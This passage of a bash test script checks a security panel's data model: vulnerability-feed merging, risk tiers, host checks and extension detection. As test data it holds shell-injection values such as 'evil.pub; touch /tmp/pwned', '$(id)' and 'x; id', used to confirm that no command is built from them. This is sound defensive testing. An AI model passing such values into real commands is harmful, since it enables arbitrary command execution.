    extUnfinished: mod.extChecks({ok:true, listOk:true, listSize:280, failed:1, incomplete:['big.pub'], editors:[{editor:'VS Code',count:3}], browsers:[], findings:[]}),
    osvNote: mod.osvLimitNote ? mod.osvLimitNote({ok:true, scanned:150, overLimit:7}) + '|' + mod.osvLimitNote({ok:true, scanned:3, overLimit:0}) : '',
    osvState: mod.sourceState({ok:true, failed:0, overLimit:7}) };
  const exRow = mod.archRow({name:'AVG-X1',severity:'High',packages:'p',fixed:'1',cves:['CVE-2026-7777'],date:'2026-01-01'});
  mod.weaponMerge([exRow], null, null, {ok:true, cves:{'CVE-2026-7777':['EUVD']}});
  const exEvidence = mod.exploitEvidence(exRow);
  const exRisk = mod.riskScore(exRow);
  const svcBase = {ok:true, localOnly:4, services:[
    {name:'sshd', unit:'sshd.service', kind:'system', reach:'all', ports:['22/tcp'], exposure:9.6, discovery:false},
    {name:'web', unit:'web.service', kind:'system', reach:'network', ports:['80/tcp'], exposure:3.1, discovery:false},
    {name:'avahi-daemon', unit:'avahi-daemon.service', kind:'system', reach:'all', ports:['5353/udp'], exposure:4.2, discovery:true}]};
  const exNoFw = mod.exposeChecks(Object.assign({}, svcBase, {firewall:false}));
  const exFw = mod.exposeChecks(Object.assign({}, svcBase, {firewall:true}));
  const exNone = mod.exposeChecks({ok:true, firewall:true, localOnly:5, services:[]});
  const binFinding = {program:'termshark', language:'Go', toolchain:'Go 1.22.0', severity:'CRITICAL', vulnCount:3,
    libraries:[{name:'stdlib', version:'1.22.0', ids:['GO-1'], fixed:'1.22.2'}], cves:['CVE-2024-0001','CVE-2024-0002'], ids:['GO-1','GO-2','GO-3'], summary:'flood'};
  const binRows = mod.buildRows(null, {vulnerabilities:[{cveID:'CVE-2024-0002'}]}, null, null, null, null, null, {ok:true, findings:[binFinding]});
  mod.weaponMerge(binRows, null, {vulnerabilities:[{cveID:'CVE-2024-0002'}]}, null);
  const pf = {ok:true, findings:[
    {program:'termshark', severity:'CRITICAL', ids:['GO-1','GO-2']},
    {program:'uv', severity:'MEDIUM', ids:['RUSTSEC-1']},
    {program:'evil', severity:'LOW', malicious:true, ids:['MAL-1']}]};
  const progFirst = mod.newProgramFindings(pf, {}, 'HIGH');
  const seen = {}; progFirst.keys.forEach(k => seen[k] = 1);
  const progAgain = mod.newProgramFindings(pf, seen, 'HIGH');
  pf.findings[0].ids.push('GO-3');
  const progNew = mod.newProgramFindings(pf, seen, 'HIGH');
  const hdKeys = ['siglevel','firewall','ports','secureboot','encryption','kernel','ssh','ioc','persistence',
    'integrity','integrity:stale','expose:x.service:22/tcp','expose:discovery','ext:summary','pkgbuild:summary','eol:mise:node:25.1.0']
    .map(id => mod.hostGuideKey({id}));
  const hdFirewallOff = mod.hostDetail({id:'firewall', label:'Firewall', status:'warn', detail:'No firewall service is running (ufw, nftables, firewalld or iptables)'});
  const hdOk = mod.hostDetail({id:'secureboot', label:'Secure Boot', status:'ok', detail:'On'});
  const hdPersist = mod.hostDetail({id:'persistence', label:'Autostart entries', status:'warn', detail:'New', entries:Array.from({length:20}, (_, i) => 'user ~/.config/autostart/e' + i + '.desktop')});
  const hdInt = mod.hostDetail(mod.integrityChecks({ok:true, available:true, ageDays:0, stale:false,
    files:[{kind:'changed',package:'coreutils',path:'/usr/bin/ls',why:'Size mismatch'},{kind:'changed',package:'coreutils',path:'/usr/bin/cp',why:'Size mismatch'},{kind:'changed',package:'pam',path:'/etc/pam.d/su',why:'SHA256 checksum mismatch'}]})[0]);
  const hdExt = mod.hostDetail(mod.extChecks({ok:true, listOk:true, listSize:3, editors:[{editor:'VS Code',count:1}], browsers:[],
    findings:[{kind:'malicious',where:'VS Code',id:'evil.pub',version:'1.0',detail:'d'}]})[1]);
  const extCmd = (id) => mod.hostDetail(mod.extChecks({ok:true, listOk:true, listSize:3, editors:[{editor:'VS Code',count:1}], browsers:[],
    findings:[{kind:'hidden-code',where:'VS Code',id:id,version:'1.0',detail:'d'}]})[1]).command;
  const hdExtBad = ['evil.pub; touch /tmp/pwned', 'evil.pub\\x24(id)', 'evil.pub\\x60id\\x60', 'evil.pub\\x27 x \\x27', 'evil.pub\\nid',
    '-x.pub', 'evil', 'evil.pub.extra', 'evil.pub ', ''].map(extCmd);
  const pkgbuildCmd = (pkg) => mod.hostCommand({package: pkg}, 'pkgbuild');
  const intCmd = (pkgs) => mod.hostCommand({id: 'integrity:changed', packages: pkgs}, 'integrity');
  const unitCmd = (unit) => mod.hostCommand({scored: true, unit: unit}, 'expose');
  const miseCmd = (name) => mod.hostCommand({source: 'mise', name: name}, 'eol');
  const hostCmdBad = {
    pkgbuild: ['x; id', 'x\\x24(id)', '-x', '.x', 'a b', ''].map(pkgbuildCmd),
    integrity: [['coreutils', 'x;id'], ['-x']].map(intCmd),
    mise: ['node; id', 'node\\x60id\\x60', '-x', 'a b'].map(miseCmd) };
  const hostCmdGood = { pkgbuild: pkgbuildCmd('lib32-gcc-libs'), plus: pkgbuildCmd('gtk+'), at: pkgbuildCmd('yay-bin'),
    integrity: intCmd(['coreutils', 'pam']), unit: unitCmd('dev-disk-by\\\\x2duuid.swap'), unitBad: unitCmd('x\\x27; id; \\x27'),
    unitDash: unitCmd('-x'), mise: miseCmd('npm:@scope/pkg'), miseAll: miseCmd('') };
  const hdSvc = mod.hostDetail(mod.exposeChecks({ok:true, firewall:false, services:[{name:'sshd',unit:'sshd.service',kind:'system',reach:'all',ports:['22/tcp'],exposure:9.6}]})[0]);
  const hdApp = mod.hostDetail(mod.exposeChecks({ok:true, firewall:false, services:[{name:'foot',unit:'x.scope',kind:'app',reach:'network',ports:['8000/tcp'],exposure:null}]})[0]);
  const weaponNoCrash = (() => { try { mod.weaponMerge(wRows, null, null); mod.weaponMerge(wRows, {ok:true,matches:{'CVE-2026-0005':'junk'}}, {}); return true } catch (e) { return false } })();

  // --- Array.isArray regression: rows read back through a QML ListView's
  // modelData marshal nested arrays into an array-like (has .length, is
  // indexable) that is NOT a real JS Array — Array.isArray() on it is
  // false. firstCve()/hasExploit() must still work via duck-typing.
  // `arguments` is a real-world example of exactly this kind of object.
  const arrayLike = (function() { return arguments; })('CVE-2026-4242');
  const isArrayLikeRealArray = Array.isArray(arrayLike);
  const duckTypedCve = mod.firstCve({cves: arrayLike});
  const duckTypedExploit = mod.hasExploit({exploitTitles: (function() { return arguments; })('t1')});

  // --- buildRows with 7 sources ---
  const allRows = mod.buildRows(
    {advisories:[{name:'A1',severity:'High',packages:'p',fixed:'1.0',issues:['CVE-1'],date:'2026-01-01'}]},
    {vulnerabilities:[{cveID:'CVE-2',vendorProject:'X',product:'Y',vulnerabilityName:'Z',dateAdded:'2026-08-01'}]},
    {cves:[{id:'CVE-3',severity:'High',score:7.5,description:'D',published:'2026-08-10'}]},
    {advisories:[{title:'Alert 1',link:'https://l',date:'2026-08-12'}]},
    {findings:[{id:'GHSA-zzzz',ecosystem:'npm',package:'p',version:'1.0',summary:'s',severity:'HIGH',references:[],aliases:[]}]},
    {advisories:[{id:'GHSA-yyyy',cve_id:'',severity:'high',summary:'s2',published:'2026-08-13',package:'q',ecosystem:'npm',packageCount:1,references:[]}]},
    {findings:[{id:'CVE-2099-0001',image:'img:latest',target:'t',package:'p',installedVersion:'1.0',fixedVersion:'2.0',severity:'HIGH',title:'t',references:[]}]}
  );
  const rowTypes = allRows.map(function(r){return r.type}).sort().join(',');

  console.log(JSON.stringify({
    ransomware1: r1.ransomware, ransomware2: r2.ransomware, ransomware3: r3.ransomware,
    installed1: r4.installed !== undefined, installed2: r5.installed === false,
    epss1: epss1, epss2: epss2,
    exploit1: exploit1,
    installed3: installed1, installed4: installed2,
    recentCount: recent.length,
    seen1: seen1, seen2: seen2,
    nnStill: nnStill, nnNew: nnNew, nnBack: nnBack, nnReload: nnReload,
    ec1: ec1, ec2: ec2, el1: el1, el2: el2,
    nvdType: nvdType, nvdScore: nvdScore,
    alertType: alertType,
    rowTypes: rowTypes,
    fixCommand: fixState ? fixState.command : null,
    fixPackages: fixState ? fixState.packages : null,
    fixVersion: fixState ? fixState.version : null,
    noFixState: noFixState,
    nonArchFixState: nonArchFixState,
    pkgNames: pkgNames,
    pkgVersions: pkgVersions,
    pkgCount: pkgCount,
    sortedNames: sortedNames,
    ghsaWithCveType: ghsaWithCveType, ghsaWithCveSeverity: ghsaWithCveSeverity,
    ghsaWithCveCve: ghsaWithCveCve, ghsaWithCveDesc: ghsaWithCveDesc,
    ghsaNoCveCve: ghsaNoCveCve, ghsaNoCveDesc: ghsaNoCveDesc,
    mergedIds: mergedIds,
    trivyWithCveType: trivyWithCveType, trivyWithCveSeverity: trivyWithCveSeverity,
    trivyWithCveCve: trivyWithCveCve, trivyWithCveUnfixed: trivyWithCveUnfixed,
    trivyNoFixCve: trivyNoFixCve, trivyNoFixUnfixed: trivyNoFixUnfixed,
    trivyRowsFilteredCount: trivyRowsFilteredCount,
    searchMatchId: searchMatchId, searchMatchPkg: searchMatchPkg, searchMatchCase: searchMatchCase,
    searchNoMatch: searchNoMatch, searchEmptyQueryMatches: searchEmptyQueryMatches,
    searchAurPackage: searchAurPackage, searchFilteredIds: searchFilteredIds,
    searchFilteredEmptyQuery: searchFilteredEmptyQuery,
    riskPlainTier: riskPlain.tier, riskKevOnlyTier: riskKevOnly.tier,
    riskKevRansomTier: riskKevRansom.tier, riskExploitOnlyTier: riskExploitOnly.tier,
    riskHighEpssTier: riskHighEpss.tier, riskExploitPlusEpssTier: riskExploitPlusEpss.tier,
    riskKevOnlyReasons: riskKevOnly.reasons.length, riskNullRowTier: riskNullRow.tier,
    flatpakNames: flatpakNames, flatpakVersions: flatpakVersions, flatpakCount: flatpakCount,
    foreignSources: foreignSources, foreignSorted: foreignSorted, foreignEmptyBoth: foreignEmptyBoth,
    isWatchedTrue: isWatchedTrue, isWatchedFalse: isWatchedFalse,
    isDismissedTrue: isDismissedTrue, isDismissedFalse: isDismissedFalse,
    dismissKeptIds: dismissKeptIds, dismissAfterWatchOverride: dismissAfterWatchOverride,
    filteredKeptIds: filteredKeptIds,
    histLen: histLen, histFirstBadge: histFirstBadge,
    sparkFlatYsMatch: sparkFlatYsMatch, sparkRangeMonotonic: sparkRangeMonotonic, sparkEmptyLen: sparkEmptyLen,
    dndSameDayIn: dndSameDayIn, dndSameDayOut: dndSameDayOut,
    dndOvernightLateIn: dndOvernightLateIn, dndOvernightEarlyIn: dndOvernightEarlyIn, dndOvernightOut: dndOvernightOut,
    dndBadInput: dndBadInput,
    osvType: osvType, osvCve: osvCve, osvNoAliasCve: osvNoAliasCve,
    osvMal: osvMalRow.malicious === true && osv.malicious === false,
    malCount: malList.length, malIds: malList.length ? malList[0].ids.length : 0, malNone: malNone,
    ssvcActive: ssvcActive, ssvcNull: ssvcNull, ssvcNone: ssvcNone,
    ev: ev, kevRowSkips: kevRowSkips, riskMsfOnly: riskMsfOnly, riskNucOnly: riskNucOnly, riskInKev: riskInKev,
    riskOverlap: riskOverlap, weaponNoCrash: weaponNoCrash, eolRowsT: eolRowsT, eolEmpty: eolEmpty,
    extRowsT: extRowsT, extClean: extClean, extNoList: extNoList,
    pkgRows: pkgRows, pkgClean: pkgClean,
    newRows: newRows,
    intNone: intNone, intChanged: intChanged, intClean: intClean, intStale: intStale,
    exNoFw: exNoFw, exFw: exFw, exNone: exNone, binRows: binRows,
    eolGrouped: eolGrouped, progNoteGone: progNoteGone, progNote: progNote, progNoteEmpty: progNoteEmpty,
    pkgKeys: [pkgKeyA.notifyKey, pkgKeyB.notifyKey], extKeys: [extKey('1.0'), extKey('2.0')],
    hdKeys: hdKeys, hdFirewallOff: hdFirewallOff, hdOk: hdOk, hdPersist: hdPersist, hdInt: hdInt, hdExt: hdExt, hdExtBad: hdExtBad, hostCmdBad: hostCmdBad, hostCmdGood: hostCmdGood, hdSvc: hdSvc, hdApp: hdApp,
    progFirst: progFirst, progAgain: progAgain, progNew: progNew,
    exEvidence: exEvidence, exRisk: exRisk,
    isArrayLikeRealArray: isArrayLikeRealArray, duckTypedCve: duckTypedCve, duckTypedExploit: duckTypedExploit,
    kevMatches: kevMatches, ucSplit: ucSplit, safeOut: safeOut, notifyOut: notifyOut, crashes: crashes, states: states, fixMerged: fixMerged,
    fixSumFixable: fixSum.fixable, fixSumTotal: fixSum.total
  }));
" "$ROOT/SentryModel.js" 2>/dev/null)

if [[ -n $model_test ]]; then
  t "SentryModel.osvRow: MAL- id is malicious, normal GHSA is not" \
    jq -e '.osvMal == true' <<<"$model_test"
  t "SentryModel.maliciousPackages: one entry per package, ids grouped, clean ones skipped" \
    jq -e '.malCount == 1 and .malIds == 2 and .malNone == 0' <<<"$model_test"
  t "SentryModel.ssvcText: active exploitation says patch immediately" \
    jq -e '(.ssvcActive | test("CISA triage")) and (.ssvcActive | test("patch immediately"))' <<<"$model_test"
  t "SentryModel.ssvcText: empty when CISA has not assessed" \
    jq -e '.ssvcNull == ""' <<<"$model_test"
  t "SentryModel.exploitEvidence: KEV > great/excellent Metasploit > other exploit > nuclei > none" \
    jq -e '.ev == ["EXPLOITED","METASPLOIT","EXPLOIT","SCANNABLE",""]' <<<"$model_test"
  t "SentryModel.exploitEvidence: a KEV row shows the next signal, not EXPLOITED again" \
    jq -e '.kevRowSkips == "METASPLOIT"' <<<"$model_test"
  t "SentryModel.riskScore: reliable Metasploit alone is HIGH, nuclei alone is ELEVATED" \
    jq -e '.riskMsfOnly == "HIGH" and .riskNucOnly == "ELEVATED"' <<<"$model_test"
  t "SentryModel.riskScore: an Arch row whose CVE is in KEV reaches CRITICAL" \
    jq -e '.riskInKev == "CRITICAL"' <<<"$model_test"
  t "SentryModel.riskScore: overlapping exploit evidence counts once (strongest)" \
    jq -e '.riskOverlap == 20' <<<"$model_test"
  t "SentryModel.eolChecks: end-of-life is a warning naming the product and date" \
    jq -e '.eolRowsT[0] | .status == "warn" and .label == "End of life: Node.js 25" and (.detail | test("mise")) and (.detail | test("2026-06-01"))' <<<"$model_test"
  t "SentryModel.eolChecks: ending soon is a note, failed source gives no rows" \
    jq -e '.eolRowsT[1].status == "info" and (.eolRowsT[1].label | startswith("Ending soon")) and .eolEmpty == 0' <<<"$model_test"
  t "SentryModel.eolChecks: installs on the same release line are one row" \
    jq -e '.eolGrouped | length == 3 and (.[0].detail | startswith("25.2.1, 25.9.0 (mise) no longer get "))' <<<"$model_test"
  t "SentryModel.eolChecks: the electron meta package and electron44 are one row" \
    jq -e '[.eolGrouped[] | select(.label == "Ending soon: Electron 44")] | length == 1 and (.[0].detail | test("electron44 44.11.2"))' <<<"$model_test"
  t "SentryModel.eolChecks: the row id names the release line, so patch updates are not new" \
    jq -e '.eolGrouped[0].id == "eol:mise:nodejs:25"' <<<"$model_test"
  t "SentryModel.programNote: names old Go programs and counts private modules" \
    jq -e '.progNote | test("2 Go programs were built before Go 1.18") and test("\\(a, b\\)") and test("2 private Go modules")' <<<"$model_test"
  t "SentryModel.programNote: says how many advisories govulncheck left out" jq -e '.progNoteGone | test("19 Go advisories were left out")' <<<"$model_test"
  t "SentryModel.programNote: nothing to say gives no note" jq -e '.progNoteEmpty == ""' <<<"$model_test"
  t "SentryModel: an AUR warning moving to another line is not a new notification" \
    jq -e '.pkgKeys[0] == .pkgKeys[1] and .pkgKeys[0] == "pkgbuild:p:pipe-to-shell"' <<<"$model_test"
  t "SentryModel: an extension update that is still flagged is not a new notification" \
    jq -e '.extKeys[0] == .extKeys[1] and (.extKeys[0] | test("1.0") | not)' <<<"$model_test"
    jq -e '.extRowsT | length == 3 and .[0].id == "ext:summary" and .[1].status == "bad" and .[2].status == "warn"' <<<"$model_test"
  t "SentryModel.extChecks: a clean scan shows one ok row saying what was checked" \
    jq -e '.extClean | length == 1 and .[0].status == "ok" and (.[0].detail | test("3 VS Code")) and (.[0].detail | test("280"))' <<<"$model_test"
  t "SentryModel.extChecks: a missing list is unknown, not ok" \
    jq -e '.extNoList[0].status == "unknown"' <<<"$model_test"
  t "SentryModel.pkgbuildChecks: a finding is a warning naming package, file and line" \
    jq -e '.pkgRows | length == 2 and .[1].status == "warn" and (.[1].label | test("evil")) and (.[1].detail | test("PKGBUILD, line 4"))' <<<"$model_test"
  t "SentryModel.pkgbuildChecks: a clean scan is one ok summary row" \
    jq -e '.pkgClean | length == 1 and .[0].status == "ok"' <<<"$model_test"
  t "SentryModel.integrityChecks: not set up gives the setup command" \
    jq -e '.intNone[0].status == "info" and (.intNone[0].detail | test("integrity-install"))' <<<"$model_test"
  t "SentryModel.integrityChecks: a changed program file is a warning naming it" \
    jq -e '.intChanged | length == 1 and .[0].status == "warn" and (.[0].detail | test("/usr/bin/ls"))' <<<"$model_test"
  t "SentryModel.integrityChecks: clean is ok and mentions permission notes" \
    jq -e '.intClean[0].status == "ok" and (.intClean[0].detail | test("today")) and (.intClean[0].detail | test("2 with different permissions"))' <<<"$model_test"
  t "SentryModel.integrityChecks: a stale result warns the timer isn't running" \
    jq -e '.intStale | length == 1 and .[0].status == "warn" and (.[0].detail | test("timer"))' <<<"$model_test"
  t "SentryModel.integrityChecks: a check that failed says so, never ok" \
    jq -e '.newRows.intFailed | length == 1 and .[0].status == "unknown" and (.[0].detail | test("^Not checked: pacman"))' <<<"$model_test"
  t "SentryModel.extChecks: an unfinished scan is named and not called clean" \
    jq -e '.newRows.extUnfinished[0] | .status == "unknown" and (.detail | test("Not fully scanned for hidden code: big.pub")) and (.detail | test("no hidden code") | not)' <<<"$model_test"
  t "SentryModel: packages past the OSV limit show as partial, with a note" \
    jq -e '.newRows.osvState == "partial" and .newRows.osvNote == "7 packages were not checked: only the first 150 are looked up.|"' <<<"$model_test"
  t "SentryModel: an EUVD-exploited CVE is tagged EXPLOITED, naming EUVD" \
    jq -e '.exEvidence.label == "EXPLOITED" and (.exEvidence.reason | test("EUVD")) and .exRisk.tier == "HIGH" and (.exRisk.reasons[0] | test("EUVD"))' <<<"$model_test"
  t "SentryModel.exposeChecks: an unsandboxed service open to all with no firewall warns" \
    jq -e '[.exNoFw[] | select(.label == "Reachable: sshd")][0].status == "warn"' <<<"$model_test"
  t "SentryModel.exposeChecks: the same service behind a firewall is a note" \
    jq -e '[.exFw[] | select(.label == "Reachable: sshd")][0] | .status == "info" and (.detail | test("systemd-analyze security sshd.service"))' <<<"$model_test"
  t "SentryModel.exposeChecks: a well-sandboxed service behind a firewall is ok" \
    jq -e '[.exFw[] | select(.label == "Reachable: web")][0].status == "ok"' <<<"$model_test"
  t "SentryModel.exposeChecks: discovery services are one info row" \
    jq -e '[.exFw[] | select(.id == "expose:discovery")] | length == 1 and .[0].status == "info" and (.[0].detail | test("avahi"))' <<<"$model_test"
  t "SentryModel.exposeChecks: nothing reachable is ok and counts local-only sockets" \
    jq -e '.exNone | length == 1 and .[0].status == "ok" and (.[0].detail | test("5 sockets"))' <<<"$model_test"
  t "SentryModel.binaryRow: a program lists in the Dev tab with its fix" \
    jq -e '.binRows | map(select(.binary)) | length == 1 and .[0].type == "osv" and .[0].packages == "termshark" and .[0].id == "3 known vulnerabilities" and (.[0].description | test("stdlib 1.22.0 → 1.22.2"))' <<<"$model_test"
  t "SentryModel.weaponMerge: a program row is marked exploited by any of its CVEs" \
    jq -e '[.binRows[] | select(.binary)][0].inKev == true' <<<"$model_test"
  t "SentryModel.newProgramFindings: programs at the threshold, or malicious, are announced" \
    jq -e '.progFirst.programs == ["termshark","evil"] and .progFirst.urgent == true and (.progFirst.keys | length == 3)' <<<"$model_test"
  t "SentryModel.newProgramFindings: nothing is announced twice" \
    jq -e '.progAgain.keys == [] and .progAgain.programs == []' <<<"$model_test"
  t "SentryModel.newProgramFindings: a new advisory in a known program is announced" \
    jq -e '.progNew.keys == ["bin:termshark:GO-3"]' <<<"$model_test"
  t "SentryModel.newProgramFindings: still-present items are reported so they are never pruned and re-announced" \
    jq -e '.progAgain.present | length == 3' <<<"$model_test"
  t "SentryModel.hostDetail: every kind of Host row has an explanation" \
    jq -e '.hdKeys | all(. != "")' <<<"$model_test"
  t "SentryModel.hostDetail: a finding explains what, why and what to do" \
    jq -e '.hdFirewallOff.text | test("What this checks") and test("Why it matters") and test("What to do")' <<<"$model_test"
  t "SentryModel.hostDetail: the command fits the finding (no firewall: install and enable ufw)" \
    jq -e '.hdFirewallOff.command == "sudo systemctl enable --now ufw && sudo ufw enable"' <<<"$model_test"
  t "SentryModel.hostDetail: a clean result has no advice and no command" \
    jq -e '(.hdOk.text | test("What to do") | not) and .hdOk.command == "" and (.hdOk.text | startswith("OK: On"))' <<<"$model_test"
  t "SentryModel.hostDetail: all autostart entries are listed, not just the first 12" \
    jq -e '.hdPersist.text | test("e19.desktop")' <<<"$model_test"
  t "SentryModel.hostDetail: changed files list every file and reinstall each package once" \
    jq -e '(.hdInt.text | test("/usr/bin/cp")) and .hdInt.command == "sudo pacman -S coreutils pam"' <<<"$model_test"
  t "SentryModel.hostDetail: a malicious VS Code extension gets its uninstall command" \
    jq -e '.hdExt.command == "code --uninstall-extension '"'"'evil.pub'"'"'"' <<<"$model_test"
  t "SentryModel.hostDetail: an extension id that isn't publisher.name gets no command (no shell injection)" \
    jq -e '(.hdExtBad | length) == 10 and all(.hdExtBad[]; . == "")' <<<"$model_test"
  t "SentryModel.hostDetail: a reachable service links to its sandbox report" \
    jq -e '.hdSvc.command == "systemd-analyze security '"'"'sshd.service'"'"'" and .hdApp.command == "ss -tulnp"' <<<"$model_test"
  t "SentryModel.hostCommand: package and mise names that could carry shell syntax get no command" \
    jq -e '[.hostCmdBad[][]] | length == 12 and all(. == "")' <<<"$model_test"
  t "SentryModel.hostCommand: a unit name that could carry shell syntax falls back to ss -tulnp" \
    jq -e '.hostCmdGood.unitBad == "ss -tulnp" and .hostCmdGood.unitDash == "ss -tulnp"' <<<"$model_test"
  t "SentryModel.hostCommand: real package, unit and mise names still get their command" \
    jq -e '.hostCmdGood | .pkgbuild == "pacman -Qi lib32-gcc-libs" and .plus == "pacman -Qi gtk+" and .integrity == "sudo pacman -S coreutils pam"
      and .unit == "systemd-analyze security '"'"'dev-disk-by\\x2duuid.swap'"'"'" and .mise == "mise ls npm:@scope/pkg" and .miseAll == "mise ls"' <<<"$model_test"
  t "SentryModel.weaponMerge: missing or junk data never crashes" \
    jq -e '.weaponNoCrash == true' <<<"$model_test"
  t "SentryModel.ssvcText: no exploitation reads as such" \
    jq -e '.ssvcNone | test("no known exploitation yet")' <<<"$model_test"
  t "SentryModel.kevRow: ransomware Known=true" \
    jq -e '.ransomware1 == true' <<<"$model_test"
  t "SentryModel.kevRow: ransomware Unknown=false" \
    jq -e '.ransomware2 == false' <<<"$model_test"
  t "SentryModel.kevRow: ransomware missing=false" \
    jq -e '.ransomware3 == false' <<<"$model_test"
  t "SentryModel.kevRow: installed field present" \
    jq -e '.installed1 == true' <<<"$model_test"
  t "SentryModel.epssMerge: scores applied to rows" \
    jq -e '.epss1 == "0.95" and .epss2 == "0.10"' <<<"$model_test"
  t "SentryModel.exploitMerge: exploit titles applied" \
    jq -e '.exploit1 == 2' <<<"$model_test"
  t "SentryModel.installMerge: fuzzy match finds acme-widget" \
    jq -e '.installed3 == true' <<<"$model_test"
  t "SentryModel.installMerge: no false positive on short vendor" \
    jq -e '.installed4 == false' <<<"$model_test"
  t "SentryModel.installMerge: whole-name matches only" \
    jq -e '.kevMatches == "false,false,true,true,true,true"' <<<"$model_test"
  t "SentryModel: unconfirmed rows stay out of notifications and fix counts" \
    jq -e '.ucSplit == "0/1/0"' <<<"$model_test"
  t "SentryModel.fixMerge: a row goes only when every CVE is patched" \
    jq -e '.fixMerged == "1/0/false/CVE-1:p:0.9 CVE-2:p:0.9 CVE-1:sudo"' <<<"$model_test"
  t "SentryModel: bad feed entries never crash the panel data" jq -e '.crashes == 0' <<<"$model_test"
  t "SentryModel.safeText: no markup survives, length is limited" \
    jq -e '(.safeOut | test("[<>]") | not) and (.safeOut | endswith("||abc"))' <<<"$model_test"
  t "SentryModel.notifyText: a title or body starting with - can't be read as a notification option" \
    jq -e '.notifyOut == [" --exec", " -u", " --image=x", " -50% off", "ok", "\u2039b\u203a-x", ""]' <<<"$model_test"
  t "SentryModel.sourceState: error, stale, partial, ok" \
    jq -e '.states == "error,stale,partial,ok"' <<<"$model_test"
  t "SentryModel.kevRecentFilter: excludes old entries" \
    jq -e '.recentCount == 1' <<<"$model_test"
  t "SentryModel.markAllSeen: marks all ids" \
    jq -e '.seen1 == true and .seen2 == true' <<<"$model_test"
  t "SentryModel.newNotifiable: still-present item not re-notified" \
    jq -e '.nnStill == 0' <<<"$model_test"
  t "SentryModel.newNotifiable: unseen item notifies" \
    jq -e '.nnNew == "NEW"' <<<"$model_test"
  t "SentryModel.newNotifiable: item back after cooldown gap notifies" \
    jq -e '.nnBack == 1' <<<"$model_test"
  t "SentryModel.newNotifiable: after reload only unseen ids notify" \
    jq -e '.nnReload == "NEW"' <<<"$model_test"
  t "SentryModel.epssColor: red for >= 0.9" \
    jq -e '.ec1 == "#e5484d"' <<<"$model_test"
  t "SentryModel.epssColor: empty for 0" \
    jq -e '.ec2 == ""' <<<"$model_test"
  t "SentryModel.epssLabel: shows percentage" \
    jq -e '.el1 == "85%"' <<<"$model_test"
  t "SentryModel.epssLabel: empty for 0" \
    jq -e '.el2 == ""' <<<"$model_test"
  t "SentryModel.nvdRow: type is nvd" \
    jq -e '.nvdType == "nvd"' <<<"$model_test"
  t "SentryModel.nvdRow: preserves score" \
    jq -e '.nvdScore == 9.8' <<<"$model_test"
  t "SentryModel.ghsaRow: type is ghsa" \
    jq -e '.ghsaWithCveType == "ghsa"' <<<"$model_test"
  t "SentryModel.ghsaRow: severity uppercased" \
    jq -e '.ghsaWithCveSeverity == "HIGH"' <<<"$model_test"
  t "SentryModel.ghsaRow: firstCve picks up cve_id when present" \
    jq -e '.ghsaWithCveCve == "CVE-2026-7000"' <<<"$model_test"
  t "SentryModel.ghsaRow: description carries an ecosystem/package tag" \
    jq -e '.ghsaWithCveDesc | contains("[npm · lodash]")' <<<"$model_test"
  t "SentryModel.ghsaRow: firstCve empty when cve_id is blank" \
    jq -e '.ghsaNoCveCve == ""' <<<"$model_test"
  t "SentryModel.ghsaRow: '\''+N more'\'' suffix for multi-package advisories" \
    jq -e '.ghsaNoCveDesc | contains("+2 more")' <<<"$model_test"
  t "SentryModel.mergeNvdAndGhsa: drops a GHSA entry duplicating an NVD CVE" \
    jq -e '.mergedIds == "CVE-2026-8000,GHSA-new"' <<<"$model_test"
  t "SentryModel.matchesSearch: matches on id" \
    jq -e '.searchMatchId == true' <<<"$model_test"
  t "SentryModel.matchesSearch: matches on packages" \
    jq -e '.searchMatchPkg == true' <<<"$model_test"
  t "SentryModel.matchesSearch: case-insensitive" \
    jq -e '.searchMatchCase == true' <<<"$model_test"
  t "SentryModel.matchesSearch: false when nothing matches" \
    jq -e '.searchNoMatch == false' <<<"$model_test"
  t "SentryModel.matchesSearch: empty query always matches" \
    jq -e '.searchEmptyQueryMatches == true' <<<"$model_test"
  t "SentryModel.matchesSearch: works on plain AUR {name,version} objects" \
    jq -e '.searchAurPackage == true' <<<"$model_test"
  t "SentryModel.filterBySearch: keeps only the matching row" \
    jq -e '.searchFilteredIds == "AVG-96"' <<<"$model_test"
  t "SentryModel.filterBySearch: empty query keeps everything" \
    jq -e '.searchFilteredEmptyQuery == 2' <<<"$model_test"
  t "SentryModel.riskScore: plain low-severity row is LOW" \
    jq -e '.riskPlainTier == "LOW"' <<<"$model_test"
  t "SentryModel.riskScore: KEV membership alone is HIGH" \
    jq -e '.riskKevOnlyTier == "HIGH"' <<<"$model_test"
  t "SentryModel.riskScore: KEV + ransomware is CRITICAL" \
    jq -e '.riskKevRansomTier == "CRITICAL"' <<<"$model_test"
  t "SentryModel.riskScore: public exploit alone is ELEVATED" \
    jq -e '.riskExploitOnlyTier == "ELEVATED"' <<<"$model_test"
  t "SentryModel.riskScore: high EPSS alone is ELEVATED" \
    jq -e '.riskHighEpssTier == "ELEVATED"' <<<"$model_test"
  t "SentryModel.riskScore: exploit + moderate EPSS combine to HIGH" \
    jq -e '.riskExploitPlusEpssTier == "HIGH"' <<<"$model_test"
  t "SentryModel.riskScore: reasons list is non-empty when points > 0" \
    jq -e '.riskKevOnlyReasons > 0' <<<"$model_test"
  t "SentryModel.riskScore: null row is LOW with no crash" \
    jq -e '.riskNullRowTier == "LOW"' <<<"$model_test"
  t "SentryModel.parseFlatpakList: parses names" \
    jq -e '.flatpakNames == "org.mozilla.firefox,com.spotify.Client,org.no.version"' <<<"$model_test"
  t "SentryModel.parseFlatpakList: parses versions, missing version is empty not dropped" \
    jq -e '.flatpakVersions == "130.0,1.2.3,"' <<<"$model_test"
  t "SentryModel.parseFlatpakList: skips the blank line" \
    jq -e '.flatpakCount == 3' <<<"$model_test"
  t "SentryModel.foreignPackages: tags each entry with its source" \
    jq -e '.foreignSources == "AUR,Flatpak"' <<<"$model_test"
  t "SentryModel.foreignPackages: AUR and Flatpak entries sorted together by name" \
    jq -e '.foreignSorted == "org.mozilla.firefox,yay-bin"' <<<"$model_test"
  t "SentryModel.foreignPackages: empty when both sources are empty" \
    jq -e '.foreignEmptyBoth == 0' <<<"$model_test"
  t "SentryModel.alertRow: type is alert" \
    jq -e '.alertType == "alert"' <<<"$model_test"
  t "SentryModel.buildRows: 7 source types" \
    jq -e '.rowTypes == "alert,arch,ghsa,kev,nvd,osv,trivy"' <<<"$model_test"
  t "SentryModel.trivyRow: type is trivy" \
    jq -e '.trivyWithCveType == "trivy"' <<<"$model_test"
  t "SentryModel.trivyRow: severity uppercased" \
    jq -e '.trivyWithCveSeverity == "HIGH"' <<<"$model_test"
  t "SentryModel.trivyRow: firstCve picks up a real CVE id" \
